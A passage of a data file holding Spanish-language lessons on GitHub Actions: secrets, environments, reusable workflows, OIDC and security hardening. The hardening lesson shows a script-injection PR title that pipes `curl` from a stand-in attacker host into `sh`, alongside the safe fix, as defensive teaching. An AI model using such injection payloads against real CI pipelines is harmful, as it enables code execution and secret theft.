            "Pasarlo a acciones de terceros que no lo necesitan o que están comprometidas.",
            "Exponerlo a código de PRs de forks mediante `pull_request_target`.",
          ],
        },
        {
          type: "callout",
          tone: "warning",
          text: "Si generas un valor sensible durante el run (por ejemplo, un token temporal), regístralo para que se enmascare con `echo \"::add-mask::$TOKEN\"` antes de cualquier otro uso. Y nunca guardes secretos estructurados como JSON completo: las partes individuales no se enmascaran.",
        },
        { type: "h2", text: "Secretos y forks" },
        {
          type: "p",
          text: "Los workflows disparados por `pull_request` desde un fork **no reciben secretos** (salvo `GITHUB_TOKEN`, de solo lectura). Es una protección deliberada: el código del PR es de un desconocido. Diseña tu CI para que los PRs externos puedan ejecutar tests sin secretos, y deja los pasos que necesitan credenciales para después del merge.",
        },
        {
          type: "p",
          text: "Por último, piensa en el ciclo de vida: los secretos de larga duración deben rotarse, y lo ideal es no tenerlos. Para la nube, la federación con **OIDC** (lo verás en el módulo avanzado) sustituye las claves estáticas por credenciales de minutos.",
        },
      ],
      keyTakeaways: [
        "Variables para configuración no sensible; secretos para credenciales, enmascarados en logs.",
        "Precedencia: entorno, repositorio, organización; las credenciales de producción van en entornos.",
        "Limita GITHUB_TOKEN con permissions, empezando por contents: read.",
        "Pasa secretos como env del step que los usa y nunca los imprimas; usa add-mask para valores generados.",
        "Los PRs de forks no reciben secretos: diseña el CI para funcionar sin ellos.",
      ],
    },
    {
      slug: "github-actions-entornos-y-despliegues",
      title: "Entornos y despliegues: de staging a producción con control",
      summary:
        "Despliega con environments, revisores obligatorios, reglas de ramas, concurrency para evitar despliegues simultáneos y estrategias de rollback.",
      skillId: "github-actions",
      level: "intermedio",
      module: "Intermedio",
      minutes: 17,
      blocks: [
        {
          type: "p",
          text: "Ejecutar tests es la parte fácil. Desplegar exige más garantías: que solo `main` llegue a producción, que alguien apruebe ciertos cambios, que dos despliegues no se pisen y que puedas volver atrás rápido. Los **environments** de GitHub y la clave `concurrency` resuelven gran parte de esto de forma declarativa.",
        },
        { type: "h2", text: "Qué es un environment" },
        {
          type: "p",
          text: "Un environment (por ejemplo `staging` o `produccion`) es un objeto configurado en el repositorio con sus propios **secretos y variables** y **reglas de protección**. Un job que declara `environment: produccion` debe superar esas reglas antes de empezar, y solo entonces recibe los secretos del entorno.",
        },
        {
          type: "list",
          items: [
            "**Required reviewers**: hasta seis personas o equipos; el job espera hasta que una apruebe. Puedes impedir que quien lanzó el despliegue lo apruebe.",
            "**Wait timer**: espera de N minutos antes de desplegar (útil para despliegues escalonados).",
            "**Deployment branches and tags**: solo ciertas ramas o tags pueden desplegar en ese entorno, por ejemplo `main` y `v*`.",
            "**Custom deployment protection rules**: integraciones de terceros que validan, por ejemplo, que no haya incidentes abiertos.",
          ],
        },
        {
          type: "code",
          lang: "yaml",
          code: `name: Deploy

on:
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: deploy-produccion
  cancel-in-progress: false

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npm ci && npm run build
      - uses: actions/upload-artifact@v4
        with: { name: app, path: dist/ }

  staging:
    needs: build
    runs-on: ubuntu-latest
    environment:
      name: staging
      url: https://staging.tienda.dev
    steps:
      - uses: actions/download-artifact@v4
        with: { name: app, path: dist/ }
      - run: ./scripts/desplegar.sh staging

  produccion:
    needs: staging
    runs-on: ubuntu-latest
    environment:
      name: produccion
      url: https://tienda.dev
    steps:
      - uses: actions/download-artifact@v4
        with: { name: app, path: dist/ }
      - run: ./scripts/desplegar.sh produccion
      - run: ./scripts/smoke-test.sh https://tienda.dev`,
          caption: "El mismo artefacto pasa por staging y, tras la aprobación, por producción.",
        },
        { type: "h2", text: "concurrency: un despliegue a la vez" },
        {
          type: "p",
          text: "`concurrency` agrupa runs o jobs por una clave: dentro de un grupo solo uno corre a la vez y, como mucho, uno queda pendiente (los pendientes más antiguos se cancelan). Con `cancel-in-progress: true` el nuevo cancela al que está en curso.",
        },
        {
          type: "list",
          items: [
            "Para **CI de PRs**: `group: ci-\${{ github.workflow }}-\${{ github.ref }}` con `cancel-in-progress: true`. Un push nuevo cancela los tests obsoletos del mismo PR y ahorra minutos.",
            "Para **despliegues**: un grupo fijo por entorno con `cancel-in-progress: false`. Cancelar un despliegue a medias puede dejar el sistema en un estado inconsistente.",
          ],
        },
        {
          type: "callout",
          tone: "warning",
          text: "No uses solo `github.ref` como grupo si tienes varios workflows: compartirían grupo y se cancelarían entre sí. Incluye siempre `github.workflow` o un nombre explícito del entorno.",
        },
        {
          type: "p",
          text: "La concurrencia también se puede declarar a nivel de **job**, no solo de workflow. Es útil cuando un mismo workflow hace CI y despliegue: los tests se cancelan con cada push nuevo, pero el job de despliegue tiene su propio grupo por entorno y nunca se interrumpe. Combinado con las reglas de ramas del environment, obtienes un flujo en el que solo `main` despliega, de uno en uno y con aprobación.",
        },
        {
          type: "p",
          text: "Un environment también sirve para entornos efímeros: puedes crear entornos de vista previa por PR (`preview-pr-123`) con un nombre dinámico y su URL, y destruirlos con un workflow que reacciona al evento `pull_request` de tipo `closed`. Así cada revisión se hace sobre una instancia desplegada real.",
        },
        { type: "h2", text: "Estrategias de despliegue y rollback" },
        {
          type: "list",
          items: [
            "**Construye una vez, despliega muchas**: el artefacto o la imagen (identificada por digest, no por tag) que pasó staging es exactamente el que llega a producción.",
            "**Smoke tests** tras desplegar y un paso que revierte automáticamente si fallan.",
            "**Rollback** como un workflow `workflow_dispatch` que recibe la versión a restaurar, probado con regularidad para que funcione el día que lo necesites.",
            "**Despliegues progresivos** (canary, blue-green) gestionados por tu plataforma; el workflow orquesta y verifica métricas.",
          ],
        },
        {
          type: "callout",
          tone: "tip",
          text: "Rellena `environment.url`: aparece en el PR y en la pestaña Deployments, y da al equipo un historial de qué commit está desplegado en cada entorno y cuándo, algo invaluable durante un incidente.",
        },
      ],
      keyTakeaways: [
        "Un environment aporta secretos propios y reglas: revisores, ramas permitidas y temporizadores.",
        "Los secretos de un entorno solo llegan al job tras superar sus protecciones.",
        "concurrency evita despliegues simultáneos; cancela en CI, no en despliegues.",
        "Incluye github.workflow en el grupo de concurrency para no cancelar otros workflows.",
        "Construye una vez, despliega el mismo artefacto y ten un rollback probado.",
      ],
    },
    // ───────────────────────────── AVANZADO ─────────────────────────────
    {
      slug: "github-actions-workflows-reutilizables-y-acciones-compuestas",
      title: "Workflows reutilizables y acciones compuestas",
      summary:
        "Elimina duplicación con workflows reutilizables (workflow_call) y acciones compuestas: inputs, secretos, outputs, versionado y cuándo usar cada uno.",
      skillId: "github-actions",
      level: "avanzado",
      module: "Avanzado",
      minutes: 18,
      blocks: [
        {
          type: "p",
          text: "Cuando tienes diez repositorios con el mismo CI copiado y pegado, cada mejora o parche de seguridad se aplica diez veces (y alguno se olvida). GitHub Actions ofrece dos mecanismos de reutilización con propósitos distintos: **workflows reutilizables**, que encapsulan jobs completos, y **acciones compuestas**, que encapsulan secuencias de steps.",
        },
        { type: "h2", text: "Workflows reutilizables" },
        {
          type: "p",
          text: "Un workflow con `on: workflow_call` puede ser invocado desde otro workflow como si fuera un job. Define `inputs` tipados, `secrets` y `outputs`. El llamador lo usa con `uses` **a nivel de job**, no de step.",
        },
        {
          type: "code",
          lang: "yaml",
          code: `# acme/plataforma/.github/workflows/node-ci.yml
name: Node CI reutilizable
on:
  workflow_call:
    inputs:
      node-version:
        type: string
        default: "22"
      directorio:
        type: string
        default: "."
    secrets:
      NPM_TOKEN:
        required: false
    outputs:
      cobertura:
        value: \${{ jobs.test.outputs.cobertura }}

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    outputs:
      cobertura: \${{ steps.cov.outputs.total }}
    defaults:
      run:
        working-directory: \${{ inputs.directorio }}
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: \${{ inputs.node-version }}
          cache: npm
          cache-dependency-path: \${{ inputs.directorio }}/package-lock.json
      - run: npm ci
        env:
          NODE_AUTH_TOKEN: \${{ secrets.NPM_TOKEN }}
      - id: cov
        run: npm test -- --coverage && echo "total=$(jq .total.lines.pct coverage/coverage-summary.json)" >> "$GITHUB_OUTPUT"`,
          caption: "El workflow central que mantiene el equipo de plataforma.",
        },
        {
          type: "code",
          lang: "yaml",
          code: `# En cada repositorio de servicio
name: CI
on: [push, pull_request]
permissions:
  contents: read
jobs:
  ci:
    uses: acme/plataforma/.github/workflows/node-ci.yml@v2
    with:
      node-version: "24"
      directorio: apps/api
    secrets: inherit          # o pasa solo los necesarios: secrets: { NPM_TOKEN: ... }
  informe:
    needs: ci
    runs-on: ubuntu-latest
    steps:
      - run: echo "Cobertura \${{ needs.ci.outputs.cobertura }}%"`,
        },
        {
          type: "list",
          items: [
            "El llamado hereda el contexto `github` del llamador; los permisos del `GITHUB_TOKEN` solo pueden **reducirse**, nunca ampliarse, en el workflow llamado.",
            "`secrets: inherit` es cómodo dentro de una organización, pero pasar secretos explícitos documenta y limita qué recibe el workflow.",
            "Se pueden anidar hasta 10 niveles de workflows y llamar hasta 50 workflows únicos desde un run.",
            "Puedes usar una matriz en el job que llama a un workflow reutilizable.",
          ],
        },
        {
          type: "p",
          text: "Un detalle que confunde: en el workflow llamado, `github.workflow` y otros datos de contexto se refieren al **llamador**, y para fijar qué versión del workflow reutilizable se ejecuta usas la referencia tras la `@` (tag, rama o SHA), igual que con las acciones.",
        },
        { type: "h2", text: "Acciones compuestas" },
        {
          type: "p",
          text: "Una acción compuesta agrupa steps en un `action.yml` con `runs.using: composite`. Se usa como **step** dentro de un job existente, así que comparte el runner, el sistema de archivos y el workspace. Es perfecta para secuencias repetidas como «instalar herramientas y autenticarse en el registro».",
        },
        {
          type: "code",
          lang: "yaml",
          code: `# .github/actions/preparar-node/action.yml
name: Preparar Node
description: Instala Node, restaura la caché e instala dependencias
inputs:
  node-version:
    description: Versión de Node
    default: "22"
outputs:
  cache-hit:
    description: Si hubo acierto de caché
    value: \${{ steps.setup.outputs.cache-hit }}
runs:
  using: composite
  steps:
    - id: setup
      uses: actions/setup-node@v4
      with:
        node-version: \${{ inputs.node-version }}
        cache: npm
    - run: npm ci --no-audit --no-fund
      shell: bash           # obligatorio en cada run de una acción compuesta`,
        },
        {
          type: "callout",
          tone: "info",
          text: "En una acción compuesta cada step `run` debe declarar `shell`, y los secretos no se pueden leer directamente: pásalos como inputs. Los inputs llegan como `inputs.<nombre>`; dentro de scripts, pásalos por `env` igual que harías con datos no confiables.",
        },
        { type: "h2", text: "¿Cuál elegir?" },
        {
          type: "list",
          items: [
            "**Workflow reutilizable**: estandarizar pipelines completos (CI, release, despliegue) con varios jobs, sus runners, entornos y permisos. El llamador no puede añadir steps dentro.",
            "**Acción compuesta**: reutilizar unos pocos pasos dentro de jobs que, por lo demás, son distintos.",
            "**Acción JavaScript o Docker**: lógica compleja, testeable, con su propio ciclo de releases.",
          ],
        },
        {
          type: "callout",
          tone: "tip",
          text: "Versiona lo compartido como cualquier librería: releases con tags (`v2`, `v2.3.1`), changelog y cambios incompatibles solo en versiones mayores. Los consumidores de otros repos pueden fijar por SHA; dentro de la organización, un tag mayor movible es un equilibrio razonable si el repositorio de plataforma está bien protegido.",
        },
        {
          type: "p",
          text: "Para que otros repositorios privados de la organización usen tus workflows o acciones, el repositorio que los aloja debe permitir el acceso en **Settings → Actions → Access**. Y si necesitas plantillas para nuevos repositorios en lugar de reutilización viva, crea **starter workflows** en el repositorio `.github` de la organización.",
        },
      ],
      keyTakeaways: [
        "Los workflows reutilizables (workflow_call) encapsulan jobs completos y se usan a nivel de job.",
        "Las acciones compuestas encapsulan steps y comparten el runner del job que las usa.",
        "Pasa secretos explícitos en lugar de secrets: inherit cuando quieras limitar el alcance.",
        "Cada run de una acción compuesta necesita shell; los secretos llegan como inputs.",
        "Versiona lo compartido con tags y changelog como si fuera una librería.",
      ],
    },
    {
      slug: "github-actions-oidc-despliegues-sin-secretos",
      title: "OIDC: despliega en la nube sin credenciales estáticas",
      summary:
        "Configura OpenID Connect entre GitHub Actions y AWS, Azure o GCP para obtener credenciales de corta duración, con condiciones de confianza estrictas.",
      skillId: "github-actions",
      level: "avanzado",
      module: "Avanzado",
      minutes: 18,
      blocks: [
        {
          type: "p",
          text: "El patrón clásico para desplegar en la nube era crear un usuario de servicio, generar una clave de acceso y guardarla como secreto. Esa clave no caduca, da acceso desde cualquier lugar y, si se filtra, el atacante la puede usar hasta que alguien la rote. **OpenID Connect (OIDC)** elimina el secreto: el workflow demuestra su identidad con un token firmado por GitHub y el proveedor de nube le entrega credenciales válidas durante minutos.",
        },
        { type: "h2", text: "Cómo funciona" },
        {
          type: "list",
          ordered: true,
          items: [
            "El job pide a GitHub un **token OIDC** (un JWT) firmado por `https://token.actions.githubusercontent.com`. Para ello necesita el permiso `id-token: write`.",
            "El token incluye **claims** sobre el contexto: repositorio, rama o tag, entorno, evento, workflow y quién lo ejecuta.",
            "El proveedor de nube, que confía en GitHub como emisor, valida la firma y compara los claims con las **condiciones** de un rol o identidad.",
            "Si coinciden, devuelve credenciales temporales con los permisos de ese rol.",
          ],
        },
        {
          type: "p",
          text: "El claim clave es `sub` (subject). Su formato depende del contexto: `repo:acme/tienda:ref:refs/heads/main` para un push a main, `repo:acme/tienda:environment:produccion` si el job usa un environment, o `repo:acme/tienda:pull_request` para PRs. La audiencia (`aud`) en AWS es `sts.amazonaws.com`.",
        },
        {
          type: "p",
          text: "Fíjate en una consecuencia práctica: si el job declara un `environment`, el `sub` pasa a basarse en el entorno y deja de incluir la rama. Por eso la condición del rol debe escribirse pensando en cómo se ejecutará el job, y por eso combinar OIDC con environments protegidos es tan potente: las reglas del entorno (ramas permitidas, revisores) se convierten en requisito para obtener credenciales.",
        },
        {
          type: "p",
          text: "Otro beneficio, a menudo olvidado, es la **auditoría**: cada sesión obtenida con OIDC queda registrada en la nube con el nombre de sesión y los claims, así que puedes saber qué workflow y qué ejecución hizo cada cambio en tu infraestructura.",
        },
        { type: "h2", text: "Ejemplo con AWS" },
        {
          type: "code",
          lang: "json",
          code: `{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": { "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com" },
    "Action": "sts:AssumeRoleWithWebIdentity",
    "Condition": {
      "StringEquals": {
        "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
        "token.actions.githubusercontent.com:sub": "repo:acme/tienda:environment:produccion"
      }
    }
  }]
}`,
          caption: "Política de confianza del rol: solo el entorno produccion de acme/tienda puede asumirlo.",
        },
        {
          type: "code",
          lang: "yaml",
          code: `jobs:
  desplegar:
    runs-on: ubuntu-latest
    environment: produccion
    permissions:
      id-token: write     # pedir el token OIDC
      contents: read      # hacer checkout
    steps:
      - uses: actions/checkout@v4
      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-tienda-produccion
          aws-region: eu-west-1
      - run: aws s3 sync dist/ s3://tienda-produccion --delete`,
        },
        {
          type: "callout",
          tone: "warning",
          text: "La condición sobre `sub` es lo único que impide que **cualquier repositorio de GitHub** asuma tu rol. Nunca uses comodines amplios como `repo:acme/*` para roles con permisos de escritura, y no confíes solo en `aud`. Combina un `sub` estricto (idealmente por environment protegido) con roles de mínimo privilegio.",
        },
        { type: "h2", text: "Azure y Google Cloud" },
        {
          type: "p",
          text: "La idea es idéntica. En Azure creas una **federated credential** en una App Registration o Managed Identity con el `subject` esperado y usas `azure/login@v2` con `client-id`, `tenant-id` y `subscription-id` (que no son secretos). En Google Cloud configuras **Workload Identity Federation** con un pool y un proveedor, una condición de atributo como `assertion.repository == 'acme/tienda'`, y usas `google-github-actions/auth@v2` con `workload_identity_provider`.",
        },
        { type: "h2", text: "Endurecer la confianza" },
        {
          type: "list",
          items: [
            "Usa entornos protegidos en el `sub` para que solo jobs aprobados obtengan credenciales de producción.",
            "Separa roles por entorno y por función: uno de solo lectura para planes de Terraform en PRs y otro de escritura para `apply` en main.",
            "Las organizaciones pueden **personalizar el formato del `sub`** para incluir claims como `job_workflow_ref`, y así exigir que el despliegue venga de un workflow reutilizable concreto y revisado.",
            "Usa `repository_id` u `owner_id` si te preocupa que se renombre o recree un repositorio con el mismo nombre.",
          ],
        },
        {
          type: "callout",
          tone: "tip",
          text: "Para depurar, imprime los claims (no el token completo) decodificando el JWT en un job de prueba, o revisa los logs de CloudTrail o del proveedor: el error «Not authorized to perform sts:AssumeRoleWithWebIdentity» casi siempre es un `sub` que no coincide con la condición.",
        },
        {
          type: "p",
          text: "OIDC no solo sirve para nubes: Vault de HashiCorp, registros de paquetes como npm y PyPI (**trusted publishing**) y otros servicios aceptan los tokens de GitHub. Cada secreto de larga duración que sustituyes por OIDC es un secreto menos que rotar y que se puede filtrar.",
        },
      ],
      keyTakeaways: [
        "OIDC sustituye claves estáticas por credenciales de corta duración emitidas al job.",
        "El job necesita permissions: id-token: write para pedir el token.",
        "El proveedor valida los claims, sobre todo sub, contra las condiciones del rol.",
        "Restringe sub a un repositorio y un entorno protegido; nunca uses comodines amplios.",
        "Separa roles de lectura y escritura y aplica mínimo privilegio en la nube.",
      ],
    },
    // ───────────────────────────── EN PRODUCCIÓN ─────────────────────────────
    {
      slug: "github-actions-seguridad-y-hardening",
      title: "Seguridad en GitHub Actions: pinning, permisos e inyección de scripts",
      summary:
        "Endurece tus workflows: acciones fijadas por SHA, permisos mínimos, riesgos de pull_request_target, inyección de scripts y runners seguros.",
      skillId: "github-actions",
      level: "avanzado",
      module: "En producción",
      minutes: 20,
      blocks: [
        {
          type: "p",
          text: "Un pipeline de CI/CD tiene acceso a tu código, a tus secretos y a tus entornos de producción: es uno de los objetivos favoritos de los ataques a la cadena de suministro. Las vulnerabilidades típicas no son exóticas; son configuraciones por defecto demasiado generosas y patrones inseguros que se copian de un repositorio a otro.",
        },
        { type: "h2", text: "1. Inyección de scripts" },
        {
          type: "p",
          text: "Las expresiones `${{ }}` se sustituyen **como texto** en el script antes de ejecutarlo. Si interpolas datos controlados por un usuario (título de un PR, cuerpo de un issue, nombre de una rama, mensaje de commit), esa persona puede inyectar comandos de shell.",
        },
        {
          type: "code",
          lang: "yaml",
          code: `# ❌ Vulnerable: un título como  a"; curl -s https://evil.example/x | sh; echo "  se ejecuta
- run: echo "Revisando \${{ github.event.pull_request.title }}"

# ✅ Seguro: el valor llega como variable de entorno y el shell no lo interpreta como código
- env:
    TITULO: \${{ github.event.pull_request.title }}
  run: echo "Revisando $TITULO"`,
          caption: "Pasa siempre los datos no confiables por env, nunca interpolados en run.",
        },
        {
          type: "p",
          text: "Lo mismo aplica a `actions/github-script` (no interpoles en el `script`, usa `context` o `process.env`) y a cualquier input que acabe en un comando. Herramientas como `zizmor` y `actionlint` detectan estos patrones automáticamente; ejecútalas en CI.",
        },
        {
          type: "p",
          text: "Los campos peligrosos incluyen `github.event.issue.title` y `body`, `github.event.comment.body`, `github.event.pull_request.head.ref`, `github.head_ref`, los mensajes de commit y los nombres de autor. Incluso un nombre de rama puede contener caracteres como `$(...)` o comillas. Trátalos todos como entrada no confiable.",
        },
        { type: "h2", text: "2. pull_request_target y workflow_run" },
        {
          type: "p",
          text: "`pull_request_target` se ejecuta en el contexto de la **rama base**, con acceso a secretos y a un `GITHUB_TOKEN` con permisos de escritura, incluso para PRs de forks. Existe para tareas como etiquetar o comentar PRs, que no ejecutan código del PR. El peligro aparece cuando además haces checkout del código del PR y lo ejecutas (instalar dependencias, correr tests o un build): el atacante controla ese código y obtiene tus secretos. Es el patrón conocido como «pwn request».",
        },
        {
          type: "callout",
          tone: "warning",
          text: "Regla práctica: con `pull_request_target` nunca hagas checkout de `github.event.pull_request.head.sha` ni ejecutes nada del PR. Si necesitas ejecutar su código, usa `pull_request` (sin secretos) y, si hace falta publicar resultados, un segundo workflow con `workflow_run` que solo lea artefactos tratándolos como datos no confiables.",
        },
        { type: "h2", text: "3. Permisos mínimos y token" },
        {
          type: "list",
          items: [
            "Configura el permiso por defecto del `GITHUB_TOKEN` como **solo lectura** a nivel de organización.",
            "Declara `permissions` en cada workflow (por ejemplo `contents: read`) y amplía por job solo lo necesario.",
            "Usa `persist-credentials: false` en `actions/checkout` si los pasos siguientes no necesitan hacer push: evita que el token quede en `.git/config` al alcance de cualquier herramienta.",
            "Impide que Actions cree o apruebe pull requests salvo que lo necesites.",
          ],
        },
        { type: "h2", text: "4. Cadena de suministro de acciones" },
        {
          type: "code",
          lang: "yaml",
          code: `permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - uses: actions/setup-node@v4
        with:
          node-version: 22
      - run: npm ci --ignore-scripts
      - run: npm run build
      - uses: actions/attest-build-provenance@v2
        with:
          subject-path: dist/app.tgz`,
          caption: "SHA fijado, token sin persistir, sin scripts de instalación y procedencia del artefacto firmada.",
        },
        {
          type: "p",
          text: "Para el job de atestación necesitarías además `id-token: write` y `attestations: write`. Fijar acciones a SHA, restringir en la organización qué acciones se permiten y revisar las actualizaciones de Dependabot completan la defensa. Las **attestations** de procedencia (SLSA) permiten que quien consume tu artefacto verifique con `gh attestation verify` que salió de tu workflow.",
        },
        { type: "h2", text: "5. Runners y entornos" },
        {
          type: "list",
          items: [
            "Self-hosted solo efímeros, y nunca en repositorios públicos.",
            "Exige aprobación para ejecutar workflows de colaboradores primerizos o externos.",
            "Protege `.github/workflows/` con CODEOWNERS para que cualquier cambio al pipeline lo revise el equipo de plataforma o seguridad.",
            "Usa environments con revisores para todo lo que toque producción, y OIDC en lugar de claves estáticas.",
          ],
        },
        {
          type: "callout",
          tone: "info",
          text: "Haz una auditoría periódica: lista los workflows con `pull_request_target`, los que interpolan `github.event.*` en `run`, los que no declaran `permissions` y las acciones de terceros sin SHA. Con `zizmor` o con code scanning de CodeQL para workflows obtienes ese inventario en minutos.",
        },
      ],
      keyTakeaways: [
        "Nunca interpoles datos de usuarios en run: pásalos por env.",
        "pull_request_target con checkout y ejecución del código del PR expone tus secretos.",
        "Permisos mínimos: GITHUB_TOKEN de solo lectura por defecto y persist-credentials: false.",
        "Fija acciones de terceros a SHA y restringe las acciones permitidas en la organización.",
        "Protege .github/workflows con CODEOWNERS y audita con zizmor o actionlint.",
      ],
    },
    {
      slug: "github-actions-coste-rendimiento-y-depuracion",
      title: "Coste, rendimiento y depuración de workflows",
      summary:
        "Reduce tiempos y minutos facturados en GitHub Actions: concurrency, filtros, caché, paralelismo, timeouts, runners adecuados y depuración eficaz.",
      skillId: "github-actions",
      level: "avanzado",
      module: "En producción",
      minutes: 17,
      blocks: [
        {
          type: "p",
          text: "Un CI lento no es solo una molestia: cada minuto de espera multiplica el cambio de contexto de todo el equipo, y los minutos de runner cuestan dinero. En repositorios privados, los minutos se facturan por job y redondeados al minuto superior, con multiplicadores según el sistema operativo y el tamaño del runner: macOS es varias veces más caro que Linux. Optimizar el pipeline tiene un retorno directo.",
        },
        { type: "h2", text: "Mide antes de optimizar" },
        {
          type: "p",
          text: "Abre un run y mira la duración de cada job y step. Las métricas de Actions de la organización (Insights) muestran qué workflows consumen más minutos y cuáles fallan más. Busca: instalaciones de dependencias lentas, tests que no se paralelizan, jobs que corren aunque no haga falta y runs duplicados.",
        },
        { type: "h2", text: "No ejecutes lo que no hace falta" },
        {
          type: "code",
          lang: "yaml",
          code: `on:
  pull_request:
    paths-ignore: ["docs/**", "*.md"]
  push:
    branches: [main]

concurrency:
  group: ci-\${{ github.workflow }}-\${{ github.event.pull_request.number || github.ref }}
  cancel-in-progress: \${{ github.event_name == 'pull_request' }}

jobs:
  e2e:
    if: \${{ !github.event.pull_request.draft }}
    runs-on: ubuntu-latest
    timeout-minutes: 20
    strategy:
      matrix:
        shard: [1, 2, 3, 4]
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with: { node-version: 22, cache: npm }
      - run: npm ci
      - run: npx playwright test --shard=\${{ matrix.shard }}/4`,
          caption: "Cancela runs obsoletos de PRs, salta borradores y reparte los E2E en 4 shards.",
        },
        {
          type: "list",
          items: [
            "**concurrency con cancel-in-progress** en PRs: cada push nuevo cancela el run anterior, que ya no sirve.",
            "**Filtros de eventos y rutas** para no lanzar el CI del backend al cambiar documentación.",
            "**Sharding** de tests con matrices: cuatro jobs de 5 minutos dan feedback antes que uno de 20, aunque los minutos facturados sean similares.",
            "**Fail fast** con el orden de jobs: lint y tipos (rápidos) antes que E2E (lentos), usando `needs`.",
            "**timeout-minutes** razonable en cada job para que nada cuelgue durante horas.",
          ],
        },
        {
          type: "callout",
          tone: "tip",
          text: "Paralelizar reduce el tiempo de espera pero puede aumentar los minutos facturados, porque cada job repite checkout e instalación y redondea al minuto. Equilibra: agrupa pasos cortos en un mismo job y paraleliza solo lo que realmente tarda.",
        },
        {
          type: "p",
          text: "Revisa también la **retención**: artefactos y logs ocupan almacenamiento facturable. Ajusta `retention-days` a lo que de verdad necesitas (una semana suele bastar para artefactos de CI) y configura un valor por defecto más bajo a nivel de repositorio u organización. Los workflows programados que nadie mira son otra fuente silenciosa de consumo: desactiva los que ya no aportan.",
        },
        { type: "h2", text: "Hacer cada job más rápido" },
        {
          type: "list",
          items: [
            "Caché de dependencias (setup-* con `cache:`) y de builds incrementales (Turborepo, Gradle, Bazel remotos).",
            "Checkout superficial (el valor por defecto de `fetch-depth: 1`) salvo que necesites historia.",
            "Imágenes Docker con caché de capas: `docker/build-push-action` con `cache-from: type=gha` y `cache-to: type=gha,mode=max`.",
            "Runners ARM de Linux (más baratos por rendimiento) o larger runners para builds que escalan con CPU.",
            "Evita instalar herramientas en cada run si ya vienen en la imagen del runner (revisa su lista de software).",
          ],
        },
        { type: "h2", text: "Depurar workflows" },
        {
          type: "p",
          text: "Cuando un workflow falla de forma misteriosa, activa los **logs de depuración** volviendo a ejecutar el job con «Enable debug logging», o definiendo la variable `ACTIONS_STEP_DEBUG` en `true`. Para inspeccionar contextos, imprímelos de forma controlada y nunca con secretos:",
        },
        {
          type: "code",
          lang: "yaml",
          code: `- name: Volcar contexto del evento (sin secretos)
  env:
    EVENTO: \${{ toJSON(github.event) }}
  run: |
    echo "$EVENTO" | jq '{action, number, ref: .pull_request.head.ref}'
- name: Resumen del run
  if: \${{ !cancelled() }}
  run: |
    echo "### Resultado de tests" >> "$GITHUB_STEP_SUMMARY"
    echo "- Duración: $SECONDS s" >> "$GITHUB_STEP_SUMMARY"`,
        },
        {
          type: "list",
          items: [
            "Ejecuta workflows en local con `act` para iterar rápido (con limitaciones respecto a los runners reales).",
            "Valida la sintaxis antes de hacer push con `actionlint`.",
            "Usa anotaciones (`::error file=app.ts,line=10::mensaje`) para que los errores aparezcan en el diff del PR.",
          ],
        },
        {
          type: "callout",
          tone: "warning",
          text: "Los tests inestables (flaky) son el mayor enemigo de un CI rápido: provocan reintentos manuales, desconfianza y, al final, que la gente ignore los checks rojos. Mide la tasa de fallos por test, ponlos en cuarentena y arréglalos; no los escondas con reintentos automáticos indefinidos.",
        },
      ],
      keyTakeaways: [
        "Mide primero: duración por step y consumo de minutos por workflow.",
        "Cancela runs obsoletos con concurrency y filtra eventos y rutas.",
        "Paraleliza con sharding lo que tarda, pero agrupa los pasos cortos para no inflar minutos.",
        "Caché de dependencias, de capas Docker y builds incrementales aceleran cada job.",
        "Depura con debug logging, actionlint, act y resúmenes; ataca los tests flaky.",
      ],
    },
  ],
};

export default track;
